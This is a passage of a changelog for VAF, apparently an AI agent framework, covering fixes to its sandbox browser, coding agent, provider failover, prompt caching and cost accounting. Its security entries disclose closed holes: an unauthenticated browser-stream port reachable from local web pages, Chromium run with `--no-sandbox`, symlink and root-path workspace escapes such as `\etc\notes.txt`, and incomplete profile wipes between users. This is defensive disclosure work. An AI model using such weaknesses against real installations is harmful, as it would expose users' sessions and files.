  went on reserving the writing slot for it. Measured from a second machine on the
  same network: reading right after joining took ten seconds and failed, and now takes
  two tenths of a second and works.

- **A room that turns somebody away now says which refusal it was.** A wrong
  invitation, one already used, an unknown room and a slot already taken all reached
  the other machine as the same blank disconnection, so an agent on the far side had
  to guess which of the four had happened - and guessed wrong. Each now arrives with
  its own reason, immediately.

- **One bad message can no longer end voting in a room.** A vote carrying a closing time
  the room could not read as a number made every later attempt to count that room's votes
  fail, on every surface: the room view, the command line, and the check that closes a vote
  when its time is up. Because messages in a room are never edited or deleted, the effect
  was permanent. The closing time is now read carefully when it arrives and again when it
  is used, so an unusable one is simply ignored and the vote keeps working.

- **A malformed message to a room is now answered instead of dropping the connection.**
  Sending a room a message whose `ext`, `body` or `to` was not an object raised an
  unhandled error instead of being refused, and over a live room connection that ended
  the connection: the sender lost its line and never learned what had happened to the
  message. The room now names the field and refuses the message the way it refuses any
  other, so the sender gets an answer it can act on and stays connected.

- **A vote whose options were typed with a stray space could be counted under an answer
  nobody was offered.** The choice a member picked was matched against the options
  exactly, stored with the space, and then counted without it. Options and choices are
  now trimmed in the same place, so what is stored is what is counted.

- **The agent now understands "yes" and "no" in the languages it is set to.** When the agent
  asks whether it was really you speaking, it matches the answer against a word list per
  language. Thai, Chinese and Korean had no list of affirmations at all, Japanese had no list
  of denials, and the Thai and Chinese denial lists held the English words under their own
  language key, so they reported as translated while matching nothing anyone would actually
  write. In those languages the answer was quietly treated as ordinary chat and the question
  stayed open. All four are filled in and checked against the live parser, including that an
  ordinary sentence merely starting with the same syllables is still not taken as an answer.
  The build now refuses a shipped interface language that can say only one of the two.

- **Japanese and Chinese kanji are drawn in the right shapes from the first frame.** The page
  declared German until the interface finished loading, and because the same character can be
  drawn differently in Japanese, Chinese and Korean, a machine carrying a Chinese font painted
  Japanese text in Chinese letterforms for that moment. The page now states its language before
  it paints, alongside the theme it already restored there.

- **A label's colon now follows the language it is written in.** Seven places built a line by
  gluing an ASCII colon onto a translated label, so a Chinese screen read `最近出现: ` with the
  Western colon and spacing that Chinese typography does not use. The separator now comes from
  the message catalogue like any other string, and a guard fails the build if a component ever
  hardcodes one beside a translated string again.

- **A file path that names a root is refused everywhere now, not just where the host
  happens to notice.** A path handed in from outside - an upload, a folder to browse, a
  peer's file push - was checked for being absolute with the rule of the machine VAF runs
  on. A Windows-style path arriving at a Linux VAF was not recognised, and since Python
  3.13 a Unix-style path arriving at a Windows VAF is not recognised either, so instead
  of a clear refusal the name was quietly reinterpreted as a relative one: asking to
  write `\etc\notes.txt` created `etc/notes.txt` inside the folder. Nothing ever left
  the folder it was allowed to touch, so no file was exposed, but the caller was handed a
  different target than the one they named. Both spellings are now refused on every
  platform and Python version.

- **A browser container that cannot start now says why.** Setting the stream password
  to something shorter than six characters made the container stop with an entirely
  empty log: the tool that writes the password file refused, and its complaint went
  nowhere. It now names the problem and the minimum before it tries, and any other
  failure of that step is printed instead of discarded.

- **Saved logins survive again, so an agent can carry a session on.** Whether the
  browser offers to remember a password was a setting inside the browser, and that
  turned out to be no place for it: a single stray toggle had switched it off in the
  running browser, and since every change of hands now wipes the profile, the setting
  would be lost at each handover anyway. It is now fixed at the container level, where
  neither can reach it, together with address autofill. This is what lets an agent get
  past a login form when a session has expired, instead of stopping there. Card
  autofill stays off on purpose: a browser an agent can drive should not fill payment
  data into whatever form it opens. Note where saved passwords belong: on a personal
  browser, whose profile is that one person's - on the shared browser they are erased
  at every change of hands, by design.

- **The browser's phishing protection is switched on, and says when it cannot work.**
  Safe Browsing was dead three times over: the launch line disabled both the list
  updates and the background fetches they ride on, and Chromium's API keys never
  reached the process because the browser is started directly instead of through
  Debian's wrapper. All three are fixed, and the protection level is now pinned by
  policy so no profile reset can lose it. One honest limit remains, measured rather
  than assumed: Google refuses the shared key Debian ships, so the lists still do not
  arrive - set your own key (`VAF_BROWSER_GOOGLE_API_KEY`) and it works, and the
  container log says on every start which of the two states it is in. Until then
  phishing protection comes, as before, from the filtering DNS and the content
  blocker. Removing those flags also restored certificate-revocation updates.

- **A personal browser no longer keeps an outdated engine forever.** Each per-user
  browser was pinned for life to the image it was first created from, so the browsers
  people actually work in were the last to receive a security fix, while the shared
  one was rebuilt. A personal browser whose image has moved on is now replaced on next
  use; the saved logins and history live in a separate volume and come back with it.

- **A browser user change now also erases the cache and the certificate store.** The
  cleanup between two people wiped the browser profile but left two neighbouring
  folders untouched: the page cache, which still held the previous person's browsed
  pages (measured: 2.8 MB naming real sites), and the certificate database, which is
  where a client certificate and its private key live - the one leftover worse than a
  cookie. Both are wiped with the profile now, and the documentation that already
  claimed the cache was erased is true for the first time.

- **The desktop window can no longer lock itself out with an old login.** A login is
  valid for 24 hours, and a window that stayed connected past that point kept working
  until the next restart, then hammered the server with its expired token forever: the
  live connection was refused while ordinary requests from the same machine were still
  answered as the local admin, so the window never showed the login page, and after a
  few minutes with "no clients connected" the tray shut the whole stack down as idle.
  An expired token from the OWN machine is now treated like no token at all - the
  desktop window reconnects under the same local-admin policy every other request from
  the machine already got. Remote devices still log in freshly, and a forged token is
  still refused everywhere.

- **A hard stop can no longer brick a personal browser.** Chromium writes a lock file
  into its profile naming the machine and process that own it. A personal browser's
  profile lives on so its logins survive, and after a hard stop (a force-removed
  container, a host reboot) the stale lock met the next container's new hostname,
  which Chromium reads as "in use on another computer" and refuses forever - the
  instance relaunched in an endless loop, and every browser open first waited out its
  full health deadline before falling back to the shared browser, minutes instead of
  seconds. The launcher now clears the stale lock before each start; nothing is lost,
  because the supervisor already guarantees only one Chromium ever runs per container.

- **The browser cleanup works inside the hardened container.** The new hardening drops
  every container capability, which took down the very tools the user-change cleanup
  and the workspace mirror relied on: a root exec could no longer create the wipe
  marker in the browser user's home, and the mirror's copy-then-chown left files under
  the wrong owner. Both now work AS the browser user - the marker is the user's own
  file, and the mirror arrives as a tar stream unpacked inside the container - so no
  capability had to be given back. Found live: the very first browser open after the
  hardening was refused by the new fail-closed handover, exactly as designed.

- **The terminal no longer fills with a memory warning that could never resolve.** The
  headless runner warned and ran a cleanup every thirty seconds once the process passed
  2 GB, but with the embedding model deliberately kept loaded the process idles above
  that line, and the cleanup cannot hand freed memory back to the operating system, so
  the same warning repeated forever at a constant figure. The warning threshold now sits
  at 4 GB, above the normal footprint, and the aggressive cleanup that unloads models
  moved from 4 GB to 6 GB accordingly. A process that actually grows still gets both.

- **An answer is no longer displaced by the rounds that come after it.** When the agent
  finished answering while its task list still held open steps, it quietly continued
  working, and each continuation replaced the reply, on screen and in the returned text.
  So a long deliverable, a list built with the browser, a summary of mails, could end up
  overwritten by a short closing remark like a confirmation that the steps were done.
  Every answer that passed validation now stays part of the reply: later rounds add to
  it instead of replacing it, and the chat bubble keeps showing it while the agent works
  on. Turns with a single answer are byte-for-byte unchanged.

- **OpenAI's newest models can use tools again.** On `gpt-5.6` (luna, terra and sol) every
  turn in which the agent wanted to use a tool came back as an error and nothing happened.
  Those models only accept tools when the request says the model should not reason first,
  and VAF never said it. It does now, for that family and only on turns that actually carry
  tools, so a plain question, an image description or a summary still gets the model's full
  reasoning. The value is deliberately not sent to every model: the older `o1`/`o3`/`o4`
  models refuse it and would have broken in exactly the same way. A future model that
  refuses for the same reason is recognised from its own error message and the turn is
  repeated immediately instead of being lost. The trade-off is stated rather than hidden:
  on `gpt-5.6`, a turn that uses tools now runs without the model's internal reasoning
  step, which is what this endpoint allows.

- **The coding agent offered itself 130 tools and was refused for it.** It collected its
  tools by scanning the whole product and leaving out three by name, so everything VAF
  ever gained landed in front of it: 11 mail tools, 20 messenger tools, 9 for calendars
  and contacts. OpenAI accepts at most 128 tools in one request, so every OpenAI coder run
  was rejected on its first step, before writing a line. It now works from a list of the
  tools a coding agent actually builds with - files, code, git, shell, tests and looking
  things up - which brings the same request to 42. That includes driving a real browser through a page it just built (clicking, filling forms), so a page is tested for working, not merely for rendering. Two settings tune the list for anyone
  who needs something else, and the tools a run cannot work without can never be removed
  by mistake. The same change closed a quieter gap beside it: a tool an account was not
  allowed to use was still being shown to the model, and only refused at the moment it was
  called.

- **Hitting the provider's rate limit no longer loses the turn.** OpenAI allows this
  account 200,000 tokens per minute per model, and with the chat and the coding agent
  sharing that window it runs full. The refusal names its own remedy - down to "please
  try again in 186ms" - but VAF only understood one of the three places providers put
  that number, waited a flat second or two instead, gave up after two tries and showed
  the error. Now the named wait is read wherever it appears, respected with a little
  extra margin, and retried for up to a minute of provider-suggested waiting (the
  budget is a setting) before an error is ever shown. The coding agent honors the same
  budget: it used to abort the entire run on the first rate-limit response, however
  short the requested wait.

- **A rejected request no longer loops.** When the provider refused, the coding agent read
  the refusal as "too much history", threw the conversation away in three steps and asked
  again with the same request - one live run repeated an identical, hopeless request 64
  times, each one paid for, and ended without ever reporting why. It now stops after the
  three compression steps and reports what the provider actually said. Which it can do
  because the provider's answer is finally written down: the log recorded only that
  something failed, never the reason.

- **The coding agent could not start at all on any `gpt-5` model.** It builds its own
  request instead of going through the shared one, and asked for a reply length in a way
  that whole generation of models rejects, so an OpenAI coder run ended on an error before
  it wrote a line. Both now read the same rules from one place, which is also what gave the
  coder the fix above for free.

- **A provider that has gone down is no longer waited for on every single message.** When
  failover is switched on and the main provider stops answering, VAF moves the request to
  the next provider in the chain. Until now it went back and knocked on the dead one first
  every time, so each message sat through the full switch-over wait before anything
  happened; and with "return to primary" turned off the opposite went wrong: it stayed on
  the stand-in for good and never looked at the main provider again, long after it had
  recovered. A provider that fails is now set aside for five minutes (adjustable, or off,
  under Settings, Advanced, Failover) and skipped in the meantime; when the time is up the
  next message you send tries it once, and it is back in use the moment it answers. Nothing
  is polled in the background, so this costs no extra requests and no tokens. A rejected
  request, as opposed to an outage, never sets a provider aside, and nothing is skipped in
  the middle of a tool call, where changing provider would break the exchange.

- **The prompt list on the right edge of the chat jumps again.** Clicking one of your
  earlier messages there did nothing at all. The chat column had just been taught to
  hold the position it was put in, because the window engine moves the view on its own
  while you read; that guard could not tell the list's own jump from one of those stray
  moves and put the view straight back, in the same frame, before anything was visible.
  The jump now announces where it is going, so it is kept instead of undone. Two more
  places quietly had the same problem and are fixed with it: returning to a chat now
  restores the position you left it at, and the sub-agent panel no longer shifts the
  conversation as it opens and closes. Reaching a message from further back than the
  chat currently shows also loads exactly the part of the history it needs, rather than
  all of it, and waits for it to be on screen instead of guessing at a delay.

- **A reply that hit the output limit no longer claims it is continuing.** The message
  shown in that case announced that it was carrying on automatically, next to a switch
  no code ever read. Nothing carried on. The message now says what actually happened,
  and the reply still ends there.

- **The archive no longer shows a strip of the chat above its own toolbar.** Opening
  an archived conversation and scrolling left a narrow band directly under the
  window's title in which the conversation slid past, above the row holding *All
  archived chats* and *Delete from archive*. That row was pinned inside the scrolling
  area, and the way browsers pin such a row put it 24 pixels lower than intended,
  leaving the band above it uncovered. It is now an ordinary header row above the
  list, so only the conversation scrolls and nothing passes over it.

### Security

- **The browser's live picture is no longer open to any page on your machine.** The port
  that carries the browser's screen accepted a connection from anything on the computer,
  and unlike the browser's control port it did not even check where that connection came
  from, so a web page open in your ordinary browser could have watched along and typed
  into the sandbox browser's session. It now requires a password that only VAF knows,
  minted once and kept in the same protected store as the database password. The same
  attack was reproduced before and after: it connected before, and is refused now.
  Takes effect after a rebuild of the browser image; an existing container keeps running
  without the password until it is recreated, and the log says which of the two it is.

- **The browser's launch line now has its own alarm, and its crashes leave no
  residue.** The flag that hides Chromium's warning bar would also hide it for a
  genuinely dangerous flag, so a CI guard now forbids the dangerous ones outright;
  and both browser container lanes run under docker-init, so a crashing Chromium can
  no longer accumulate zombie processes in a long-lived container.

- **Saved browser logins are now encrypted on disk.** The per-user cookie store held
  live login tokens for every site a session was saved for, online banking included, in
  readable files. Those files now use the same encryption as chats and memories; stores
  written before the change are encrypted automatically at the next start, and a run
  that needs the file in the clear works on a short-lived, owner-only staging copy that
  is folded back encrypted when the run ends.

- **A browser user change now wipes the whole profile, provably, or refuses.** On the
  shared browser a change of hands used to run a quick cookie sweep whose deeper half
  silently fails on current Chromium, and any failure was only logged - the next person
  could inherit the previous person's live logins, history, saved passwords and autofill.
  Now every change of hands wipes the whole Chromium profile, VAF confirms the wipe
  actually happened before anyone gets the browser, and a wipe that cannot be confirmed
  refuses the handover outright and records a security event instead of proceeding. Two
  people asking for the browser at the same moment can no longer interleave their
  handovers either; the second one simply waits its turn.

- **The sandbox browser now runs Chromium with its own sandbox switched on.** It never
  was: the container could not create the namespaces Chromium's sandbox needs, so the
  browser ran with `--no-sandbox` and a malicious page that broke out of a renderer had
  the whole container. The blocker turned out to be Docker's default seccomp profile,
  nothing else, so the browser now starts with a profile that is Docker's default plus
  exactly the namespace calls the sandbox needs, and with all container capabilities
  dropped except the one Chromium's process broker requires. This applies to the shared
  browser and to every per-user browser alike, and needs one image rebuild plus a
  container recreate to take effect. On a runtime that does not apply the profile the
  browser falls back to the old behaviour and says so loudly in its log instead of
  refusing to start.

## [0.1.0a26] - 2026-08-25

### Added
- **The usage log says how much of each request was served from cache.** Every line in
  `logs/usage_*.log` now carries `cache_hit` as a percentage beside the raw token counts,
  so a session's behaviour can be read without adding anything up by hand. A provider
  that reports nothing about its cache leaves the field out entirely rather than printing
  a zero, so a lane that cannot measure does not look like a lane that is not working.

### Changed
- **The Soul questionnaire's first step asks a plainer question.** "What are the
  undeniable truths it lives by?" read like a mission statement and gave you
  little to actually write down. The step now asks for the principles your agent
  follows when it decides something: what it is there for, how it works, and how
  it carries itself. The German wizard also drops the loftier step names:
  "Kernwahrheiten" is now "Grundsätze", and "Vibe" is now "Tonfall". Only the
  labels on screen change. The Soul file keeps its English section headings, so
  an existing `soul.md` and everything that reads it are untouched. The footnote
  about that file being English now gives the actual reason: language models
  cover English most broadly, so the same instructions land the same way on
  whichever model you run.

### Fixed
- **The Memory page could come up empty, saying only "Failed to fetch graph".**
  Starting VAF straight into the tray, which is what the macOS app icon does, ran two
  imports of the memory package at the same moment: the tray checking whether the
  database is up, and the web server mounting the memory routes. The package pulled all
  of its public names in at import time, and one of them leads back into the package
  itself. In a single thread Python absorbs that; with two, each waits for a lock the
  other holds, and the interpreter gives up on the import. The routes were then never
  mounted, so every memory request answered with a plain 404 and nothing on screen said
  why. Storing anything failed just as quietly. Those names are now resolved on first
  use instead of at import, so the two starts no longer collide. Nothing about how you
  use memory changes, and the same names remain importable from the package as before.
- **Two things happening at once can no longer make a call vanish from the spend
  record.** The daily record is read, updated and written back as a whole, and several
  parts of VAF write into the same one: the web workers, the tray, background runs and
  every coding sub-process. Two of them starting at the same moment each wrote their own
  total, and whichever finished last overwrote the other, so a call was simply never
  counted. A half-written file read back as an empty record, which reset the day and
  left the daily spend limit with nothing to measure until the next write. Writers now
  take turns, per account, so two accounts never wait on each other.
- **What the agent did during a turn is no longer rewritten the moment the turn ends.**
  Every finished turn used to have its intermediate steps replaced by a short summary.
  That kept the conversation small, but it changed the middle of what gets sent, and a
  provider only charges the reduced rate for the part at the beginning that is unchanged
  since last time. So the first message of every new turn was paid for in full. The
  steps now stay as they are and are only condensed once the conversation genuinely
  approaches its limit, using the same threshold that already governed that. Measured
  against a live account, the first request of a new turn went from nothing reused to
  more than eighty per cent. This helps on every provider, including a local model,
  where it shows up as a faster first word rather than a smaller bill.
- **The agent keeps a steady set of tools instead of a new one every message.** It used
  to be handed only the handful of tools it seemed to need right then, which sounds
  frugal but meant every message looked new to the provider and nothing at all could be
  reused, not the tools and not the instructions or the conversation behind them. It now
  carries a fixed set of the tools it always needs, memory, delegation and the ability to
  look for others, and simply restricts which of them it may reach for on a given turn.
  Anything outside that set is still found and added the moment it is needed, and stays
  for the rest of the conversation. Measured against a live account: seven in ten tokens
  of a chat request are now reused, and the same conversation costs a third less. On
  providers that cannot express this, nothing changes.
- **The agent's instructions stopped being rewritten on every message.** Alongside the
  clock, two more parts of the instructions changed from turn to turn: the guidance the
  agent loads for the current kind of task, and the list naming which tools it may reach
  for. Both sat near the front, so both threw away the discount on everything behind
  them. They now travel at the end of the conversation, and the instructions themselves
  are byte-for-byte identical from one message to the next. Nothing was dropped and
  nothing was frozen: the guidance still adapts to what you asked for, it just no longer
  costs the whole request to do so.
- **A conversation with the agent got dramatically cheaper after the first message.**
  Providers charge about a tenth for the part of a request they have already seen, but
  only for the stretch at the very beginning that has not changed since. The current
  time sat near the front of the agent's instructions, so every turn looked new and the
  whole request was billed at full price, every time. The clock now travels in a short
  block at the end of the conversation, where it costs only itself. Measured against a
  live account with the same three questions: the chat request went from nothing served
  from cache to 97 per cent. The agent still knows the time, and its instructions say
  where to look for it.
- **A block that came and went no longer sits at the very front of the agent's
  instructions.** Providers charge far less for the part of a request they have seen
  before, but only for the stretch at the beginning that is unchanged. One status
  block was inserted ahead of everything else whenever the agent switched into
  planning mode, and switched off again two turns later, which made the whole
  request look new every time. Measured on a live account, the chat request was
  paying full price on every single turn while a neighbouring lane on the same
  account paid a tenth. The block is unchanged and still shown, it now sits at the
  end of the instructions instead of the start.
- **The usage view counted every call's tokens against the wrong call.** Providers
  report what a request cost in a final piece of the response that carries no text,
  so VAF recorded the figures but read them one step too early: each call was booked
  with the previous call's token counts, and the very first call of a session was
  booked with a rough guess instead. Totals over a long session came out close
  enough that nothing looked wrong, while any single line was somebody else's. The
  figures are now read after the response ends, including when a reply is cut short.
  Records written before this are not corrected; they were never far off in total.
- **An account without admin rights no longer receives cost amounts in the usage
  view.** The page has always been meant to show you your own consumption and to
  keep what the instance's API keys cost to the operator, and the filter that did
  that named the fields to remove rather than the fields to send. Anything the
  records learned afterwards therefore went out by default: the per-currency
  amount has been included since it was added, and the new figure for what
  caching saved would have followed it. The filter now names what may be sent, so
  a field added later is withheld until somebody decides otherwise. Your own token
  and call counts are unchanged, including how much of your prompt was served from
  a cache.
- **The cost figure now counts what a cached prompt actually costs, and the daily
  spend limit counts with it.** Every provider serves the repeated part of a long
  conversation from a cache and bills it at a fraction of the normal price, and none
  of that reached the estimate. On Anthropic the cached part was not counted at all,
  so the figure was far too low and a daily limit did not stop where you set it. On
  OpenAI and the providers shaped like it the whole prompt was charged at full price,
  so the figure was too high. Both are corrected, per provider, at the cached rate
  each one publishes. Where a provider publishes no cached rate the full price is
  still assumed, which keeps the figure an upper bound rather than a guess. The Usage
  view can also show how much of what you send is being served from a cache, and a
  provider that does not report it is shown as not reporting rather than as zero.
- **Four provider settings can no longer be changed by everyone on the network.**
  Whether Anthropic caches the prompt, whether Anthropic and Google show their
  reasoning, and which endpoint the browser agent, local vision and the failover
  lane send their prompts to were all writable by any non-admin account on the
  machine's network. The first three decide what every request on the instance
  sends and therefore what everyone's tokens cost; the last decides where prompts
  leave the machine. All four are now admin-only, like the other backend settings
  around them. If you changed one of them from a non-admin account, ask an admin
  to set it instead.
- **Provider errors reach the log again.** When a model provider refused a request,
  VAF showed the error in the chat but wrote nothing to `logs/backend_*.log`, even though
  the debugging guide has always said that is where provider errors go. The line meant to
  write it named a module that does not exist, and because the write is wrapped in a
  catch-all the failure was silent, for every provider, since the line was written. It
  writes now. A check was added alongside it: an import naming a module that was never
  there now fails the test suite instead of quietly removing a feature.
- **The first-run setup no longer looks like a login, and its step bar fits on one
  line.** The header above every setup step announced "User Login" on a page where
  nobody has an account yet; during setup it now says so, in your language. The bar
  underneath it has five steps but was laid out on a grid built for four, so the
  last step dropped underneath the fourth instead of standing next to it, and the
  "Veyllo API" label broke over two lines. Both are fixed, and two German lines on
  the agent-name step got their umlauts back.
- **The interactive browser works on Apple Silicon.** Its window stayed empty and
  the server answered a 502, and it could not be repaired either, because the
  browser image refused to build on an arm64 machine at all: the build fetched the
  display server package for the wrong processor and the install broke off. The
  processor is now taken from the builder instead of defaulting to Intel, and a
  build that cannot tell which processor it is for stops and says how to tell it,
  rather than guessing. On an Intel machine the guess happened to be right, which
  is why this never showed up anywhere else.
- **A browser that shows you nothing is no longer called healthy.** The browser
  container has two halves: the part the agent steers and the part you actually
  see. Only the first was checked, so a container whose picture never came up was
  handed out as working and greeted you with an error the moment you opened it.
  Both halves are checked now, in the container itself and before a browser is
  handed to you, and the log names which half failed and what to do about it.
- **The containers VAF builds itself are rebuilt when you start it.** The browser
  and the speech container are built from the source on your machine rather than
  downloaded, and starting VAF reused whatever had been built before, however old.
  One machine ran an image sixteen days behind its own code, missing a whole
  feature, with everything reporting healthy the entire time. Updating could not
  have fixed it either, because updating never rebuilds these. They are rebuilt on
  start now, which costs seconds when nothing changed. A build that fails also
  reports what the builder said instead of blaming the clock.
- **The chat follows the answer again, and stays put while you read.** Sending a
  message did not bring the view back down to the newest content, so your own
  message and the whole reply could appear out of sight below. Reading something
  further up while an answer was still arriving pulled you back down. In the
  desktop window it was worse: with an image in the conversation, every single
  keystroke jumped the view onto that image. Four separate causes, from a
  detection that was never switched on to a scroll instruction that this window
  ignores entirely. Sending now returns the view to the newest message, and
  scrolling up holds where you left it.
- **Local image recognition works.** Asking about an attached image answered that
  vision was unavailable, even with everything configured. The second file a local
  model needs to see pictures was being fetched under a name only one model family
  uses, so for the other the download failed, and the failure went to the screen
  for a moment instead of into the log. The name is now read from where the file
  actually lives, and a failure is written down.
- **Stopping VAF stops VAF.** The stop command reported success while everything
  kept running, or claimed nothing was running while it was. Afterwards an update
  could install fine and you would still be served the old version, with nothing
  to indicate it. On macOS the same command also left the web interface holding its
  port, because two of the commands it used exist only on Linux.
- **You get the browser back when the agent is done with it.** If you had opened
  the interactive browser yourself, the agent only borrows it and is supposed to
  hand it back at the end, on the page it left behind. Instead the window stayed
  in the agent view for good, with neither control nor that page. The browser can
  run as your own instance or as the shared one, and which of the two you get is
  decided separately when you open it and again when an agent starts. If that
  answer changed in between, the agent handed the browser back to a different one
  than you were holding, so the message that you may take over was never sent at
  all and your window waited for it forever. The hand-back now follows your
  session wherever it is.
- **A release cannot be published unless the frontend builds first.** The release
  check ran the Python tests only, so a version could be published, and offered to
  everyone as an update, without the web interface having been built on any
  machine. That is exactly how the previous release shipped an app that stopped at
  the splash screen. The frontend is now built on Linux, macOS and Windows before
  a release is created.

## [0.1.0a25] - 2026-08-24

### Fixed
- **The app comes up again after updating.** On a fresh install the frontend
  refused to build, so the update finished and then the window never showed
  anything but the splash screen. A test file that no test runner has ever run
  sat inside the production type check; the frontend framework used to discard
  its errors and, from its latest version on, no longer does. Test files are
  excluded from the build's type check now, which is what they always were in
  effect.
- **An update no longer blocks every update after it.** Building the frontend
  rewrites a generated file, and the updater read that as an unsaved change of
  yours and refused to continue - the same deadlock a lockfile caused once
  before. Anyone whose update left them stuck can update again.

### Fixed
- **A button you cannot read no longer appears in dark mode.** Hovering the
  update button turned it dark while its label stayed dark, so the label
  vanished. The dark theme re-points the colour named "white" to its dark
  surface tone, and these buttons asked for "white" on hover; every other
  button of the same shape already asked for the light grey it meant. The same
  slip is fixed in the confirmation dialog and on the microphone gate's drag
  handle, which was supposed to light up and never did.

### Changed
- **The frontend is built in CI now, on Linux, macOS and Windows.** Nothing in
  the pipeline installed or built it before, so a dependency bump could pass
  every check and still leave users with an app that would not start. The build
  installs strictly from the committed lockfile, so a lockfile that disagrees
  with the dependency list fails loudly instead of being quietly worked around.
  It found such a disagreement immediately: the committed lockfile was missing a
  package that stricter npm versions insist on, which is why installing on a Mac
  failed. It is regenerated here, and accepted by both npm versions now.

## [0.1.0a24] - 2026-08-23

### Fixed
- **The searching magnifier is back, at full size.** The scene where the agent
  hunts with a magnifier and the search dust flares up had been switched off in
  the actions timeline because it was assumed there was no room for it. There
  usually is: the timeline now measures the space beside the chat column and
  plays the whole scene whenever it fits, which on a normal window is always.
  Only a genuinely cramped column, or a phone, falls back - and that fallback is
  no longer a figure merely glancing about, but a compact magnifier sweeping
  inside the agent's own square, on the same clock and in the same phase as the
  glance.
- **A chat no longer dies with a provider error when the agent corrects
  itself.** When the agent caught itself claiming a tool result it had not
  received, it re-asked with a correction, and on Veyllo that second request
  came back as an error twice in a row, leaving the raw error text where the
  answer belonged. Measured against the gateway: it refuses a request in which
  the agent speaks again after a tool result without the conversation being
  handed back to the person. The correction now travels as such a turn, which
  is what the same code already does for local models, and the identical
  request that failed comes back answered.
- **A reopened chat shows its own pictures again.** A picture sent with a
  message was stored and was still on the server, but reopening the chat left
  the message without it: the browser rebuilt each message field by field when
  it loaded a conversation, and the attachments were not among the fields it
  carried over. They are now, so a chat looks the same after a reload as it did
  when it was written.
- **Copying now works where it quietly did nothing.** Six places offered a copy
  button that could fail without saying so: the verification codes in the
  Telegram and Discord setup, the device code in the GitHub setup, the network
  address in Settings, a newly created user's password, and the two-factor key
  during login. Reached over the local network rather than on the machine
  itself, the browser does not offer the clipboard at all there, so the press
  either did nothing or broke the dialog it was in. All of them now fall back to
  a way of copying that works anywhere.
- **A link inside a chat's workspace can no longer lead out of it.** Every
  workspace lane (browsing, upload, delete and the new folder action) decided
  "is this still inside the chat's folder" by comparing text. A symbolic link
  that lives inside the workspace and points elsewhere passes that test, so the
  read or write landed at the link's target instead. Containment is now decided
  on resolved paths, for all four lanes at once, and a folder or file name that
  carries a separator or an invisible character is refused as bad input instead
  of failing as an internal error.
- **Idle windows stop pretending to work.** A specialist window opened by hand
  used to claim activity that did not exist: the Coder said "Planning…", every
  window's banner said "Starting - waiting for the agent…", the Librarian said
  "Scanning", consoles said "Waiting for output…" - all with no run behind
  them. Every one of these now tells the truth while idle, and the spinners
  only spin when something actually runs.
- **You are no longer offered tools your account cannot use.** The per-user tool
  permission was enforced only when a tool was actually called, so a tool an
  administrator had disabled still appeared in the `/` suggestions - and the
  refusal arrived after you picked it. Every tool list the app sends now carries
  only what that account may run, and it errs on the side of hiding an entry if
  the permission lookup fails.

- **Escape closes the workspace window, and closes exactly one thing.** The
  chat's workspace explorer could only be left through the X in its header:
  Escape did nothing there, so a delete confirmation, which covers that X, left
  no way out but answering it. Escape now steps back one level, innermost
  first: the delete confirmation, then the right-click menu, then a half-typed
  folder name, then the search box, then the window. It is also no longer a
  press that dismisses two things at once. The app answers Escape in one place
  now and hands it to the topmost thing on screen only, so a panel open beside
  the chat no longer closes underneath the dialog you meant to leave.
- **Reopening the workspace window lands where you expect.** Closing it kept
  the folder you had drilled into, the workspace you had opened from the list
  of all workspaces, and the search you had typed, so opening it again from a
  chat could show another chat's files, or that list instead of the chat's own
  folder, with a Back button that looked live and did nothing. Closing it now
  clears all of that.

### Added
- **A specialist's window shows the specialist.** The generic glyph in the top
  left of every sub-agent window is now the agent itself, wearing its trade's
  colour, so a window is recognisable as that specialist's workplace at a
  glance. All eight window headers draw the same seat, and the kinds and their
  colours are declared once instead of in three places.
- **Each specialist wears its own colour in the picker.** In the sub-agent
  window the researcher, the document writer and the librarian now carry their
  trade's colour in the agent's body while the eye stays white, so you can tell
  them apart before reading the name. The coder keeps the plain body: its
  workplace is a code editor, black and white like the tools it imitates.
- **Every chat has a header, and its name is where you rename it.** The chat's
  name now stands at the top of the conversation, and clicking it renames the
  chat right there, through the same lane the sidebar has always used. The
  header has no edge of its own: it is the same colour as the page behind it,
  and the text scrolling up dissolves into it instead of sliding under a line.
  On a phone the app's own top bar carries the name instead, so there is still
  only one bar.
- **The specialists sit in that header now, left to right.** The globe, the
  specialists you picked and the plus that adds one used to run down the right
  edge of the conversation; they now run along the header, in the same order,
  and the plus stays in one place instead of sliding down as specialists
  arrive. Nothing about picking or opening them changed.
- **An agent reply can be read aloud, saved, copied and asked again.** Next to
  the timestamp under every reply sit four small actions. Read aloud moved here
  from beside the bubble, where it sat alone and read as a different kind of
  control than the rest; it now also reaches replies from a turn that used
  tools, which never had it. Save writes that reply
  to a Markdown file through your own system's Save dialog. Copy puts the same
  Markdown on the clipboard, and now works over the local network too, where
  the browser's own clipboard is simply not available and copying used to do
  nothing at all. Ask again is offered on the newest reply only, and only while
  the chat is idle: it asks once before it fires, then discards that exchange
  and puts the same question again. It is refused while an answer is still
  being written and while a specialist of that chat is still working, so
  nothing that is still being produced can be thrown away.
- **The workspace window gets a right-click menu.** Right-clicking the file
  area of a chat's workspace offers "New folder" (a draft tile in the grid:
  type the name, Enter creates it) and "Upload files"; right-clicking a
  folder adds "Open folder" and "Delete folder". Until now a folder could
  only be created here from the Coder window's idle Explorer.
- **`vaf.contained_path`, `vaf.safe_entry_name`, `vaf.PathEscape`**: keeping a
  path that came from outside inside the directory it may touch, now part of the
  public framework surface. Containment is decided on resolved paths, so a
  symlink cannot carry a caller out of the root, and a path that does not exist
  yet still gets an answer, which is what a tool needs before it creates
  anything. See docs/EMBEDDING.md.
- **Specialist windows are useful while they rest, and windows you opened
  stay yours.** Idle now moves INTO each window's own face instead of
  replacing it. The Librarian shows this chat's workspace inside its own
  folder view - the same explorer it uses when working, only now the rows
  are yours to click: folders drill in, files open straight into the right
  viewer (code, document, image, web page), until the Librarian itself
  starts working. The Coder keeps its editor and, like any editor before a
  project is opened, says so - while its Explorer offers the workspace, and
  a clicked file opens read-only in its own tabs. Whatever folder you are
  looking at travels with your next message, so "sort this" means the
  folder on your screen. In the Coder you can also mark a folder as the
  project - the next run then continues in exactly that folder instead of
  creating a fresh one; the welcome screen offers the folders around you as
  one-click picks, and a right-click in the Explorer opens a small context
  menu that can pick a project, open a folder, or create a new folder right
  there in the workspace. And every hand-opened specialist window follows
  the browser's rule: it never closes itself after a run, successful or
  not - only your own close or a chat switch ends it. A window that already
  shows a finished run keeps showing it - that result is the useful view
  after work.
- **Your specialists now have a window you can just open.** Clicking a
  sub-agent in the rail opens its window whether or not it is running, the way
  the globe opens the browser, and clicking it again slides it away. While a
  window is open the message box shows which specialist you are in - and the
  agent is told the same thing, so "fix the failing test" typed with the Coder
  open is understood as being about that work, and the agent knows it can hand
  it straight to the Coder instead of answering into the void. Each specialist
  wears its own colour there - the one its window already uses, so the
